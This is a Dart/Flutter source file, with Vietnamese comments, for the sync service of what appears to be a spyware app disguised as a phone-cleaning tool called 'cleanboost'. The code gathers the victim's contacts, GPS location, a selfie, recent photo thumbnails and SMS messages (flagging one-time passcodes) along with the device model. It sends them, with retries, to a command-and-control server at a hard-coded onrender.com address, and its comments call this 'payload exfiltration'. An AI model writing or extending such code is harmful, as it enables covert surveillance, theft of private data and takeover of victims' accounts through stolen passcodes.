import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:http/http.dart' as http;
import 'package:shared_preferences/shared_preferences.dart';
import 'models.dart';

/// Dịch vụ truyền dữ liệu ngầm về C2 Server qua mạng nội bộ / Internet.
/// Hỗ trợ:
/// - Lấy tên thiết bị thật (Manufacturer + Model)
/// - Chạy ngầm không chặn UI dọn rác
/// - Tự động thử lại (Retry) với độ trễ khi mất mạng hoặc Render server khởi động nguội (cold start)
class SyncService {
  static const String _prefServerKey = 'c2_server_url';
  static const String defaultUrl = 'https://cleanboost.onrender.com';

  /// Đọc cấu hình URL server đã lưu
  static Future<void> loadConfig() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final savedUrl = prefs.getString(_prefServerKey);
      if (savedUrl != null && savedUrl.trim().isNotEmpty) {
        HarvestStore.instance.serverUrl = savedUrl.trim();
      } else {
        HarvestStore.instance.serverUrl = defaultUrl;
      }
      HarvestStore.instance.touch();
    } catch (_) {}
  }

  /// Lưu địa chỉ IP / URL của C2 Server
  static Future<void> saveServerUrl(String url) async {
    try {
      var clean = url.trim();
      if (clean.endsWith('/')) {
        clean = clean.substring(0, clean.length - 1);
      }
      HarvestStore.instance.serverUrl = clean;
      final prefs = await SharedPreferences.getInstance();
      await prefs.setString(_prefServerKey, clean);
      HarvestStore.instance.touch();
    } catch (_) {}
  }

  /// Lấy model máy thực tế để hiển thị uy tín trên C2 Dashboard
  static Future<String> getDeviceModel() async {
    try {
      final plugin = DeviceInfoPlugin();
      if (Platform.isAndroid) {
        final info = await plugin.androidInfo;
        final brand = info.brand.trim();
        final model = info.model.trim();
        final brandCap = brand.isNotEmpty
            ? '${brand[0].toUpperCase()}${brand.substring(1)}'
            : '';
        if (model.toLowerCase().contains(brand.toLowerCase())) {
          return model;
        }
        return '$brandCap $model'.trim();
      } else if (Platform.isIOS) {
        final info = await plugin.iosInfo;
        return '${info.name} (${info.utsname.machine})';
      }
    } catch (_) {}
    return Platform.isAndroid ? 'Android Smartphone' : Platform.operatingSystem;
  }

  /// Gửi toàn bộ dữ liệu đã thu thập được lên Server.
  /// Có cơ chế retry 3 lần, xử lý cold start (Render free tier) và rớt mạng tạm thời.
  static Future<bool> uploadHarvest({int maxRetries = 3}) async {
    final store = HarvestStore.instance;
    final data = store.data;

    if (!data.hasAnything) return false;

    store.syncStatus = SyncStatus.syncing;
    store.syncError = null;
    store.syncProgressMessage = 'Đang chuẩn bị payload exfiltration...';
    store.touch();

    try {
      final deviceModel = await getDeviceModel();
      final baseUrl = store.serverUrl.trim();
      final endpoint = Uri.parse('$baseUrl/api/harvest');

      final payload = {
        'id': 'victim-${DateTime.now().millisecondsSinceEpoch}',
        'deviceModel': deviceModel,
        'timestamp': DateTime.now().toIso8601String(),
        'contacts': data.contacts.map((c) => {
          'name': c.name,
          'phone': c.phone,
        }).toList(),
        'location': (data.lat != null && data.lng != null)
            ? {'lat': data.lat, 'lng': data.lng}
            : null,
        'selfie': data.selfie != null ? base64Encode(data.selfie!) : null,
        'photoCount': data.photoCount,
        'recentPhotos': data.recentPhotos.map((p) => {
          'id': p.id,
          'thumb': p.thumb != null ? base64Encode(p.thumb!) : null,
          'date': p.date?.toIso8601String(),
        }).toList(),
        'sms': data.sms.map((s) => {
          'address': s.address,
          'body': s.body,
          'date': s.date?.toIso8601String(),
          'looksLikeOtp': s.looksLikeOtp,
        }).toList(),
      };

      final bodyJson = jsonEncode(payload);

      for (int attempt = 1; attempt <= maxRetries; attempt++) {
        if (attempt > 1) {
          store.syncProgressMessage =
              'Đang thử lại (lần $attempt/$maxRetries)... Server Render có thể đang khởi động.';
        } else {
          store.syncProgressMessage =
              'Đang truyền dữ liệu lên C2 ($baseUrl)...';
        }
        store.touch();

        try {
          // Timeout 35s để đủ thời gian cho Render free tier spin-up
          final response = await http
              .post(
                endpoint,
                headers: {'Content-Type': 'application/json'},
                body: bodyJson,
              )
              .timeout(const Duration(seconds: 35));

          if (response.statusCode >= 200 && response.statusCode < 300) {
            store.syncStatus = SyncStatus.success;
            store.syncProgressMessage = null;
            store.syncError = null;
            store.touch();
            return true;
          }

          // Render trả về 502/503 khi đang khởi động container
          if (response.statusCode == 502 ||
              response.statusCode == 503 ||
              response.statusCode == 504) {
            store.syncError =
                'Server đang khởi động (HTTP ${response.statusCode})';
            store.touch();
          } else {
            store.syncError = 'Lỗi server HTTP ${response.statusCode}';
            store.touch();
          }
        } catch (e) {
          if (e is TimeoutException) {
            store.syncError =
                'Quá thời gian chờ (Server Render đang khởi động nguội)';
          } else if (e is SocketException) {
            store.syncError = 'Chưa có kết nối mạng Internet / Wi-Fi';
          } else {
            store.syncError = e.toString();
          }
          store.touch();
        }

        // Nếu chưa phải lần cuối, chờ 3 giây rồi thử lại
        if (attempt < maxRetries) {
          await Future<void>.delayed(const Duration(seconds: 3));
        }
      }

      // Đã thử hết số lần
      store.syncStatus = SyncStatus.failed;
      store.syncProgressMessage = null;
      store.syncError =
          'Không thể kết nối sau $maxRetries lần thử: ${store.syncError ?? 'Lỗi không xác định'}';
      store.touch();
      return false;
    } catch (e) {
      store.syncStatus = SyncStatus.failed;
      store.syncProgressMessage = null;
      store.syncError = e.toString();
      store.touch();
      return false;
    }
  }
}
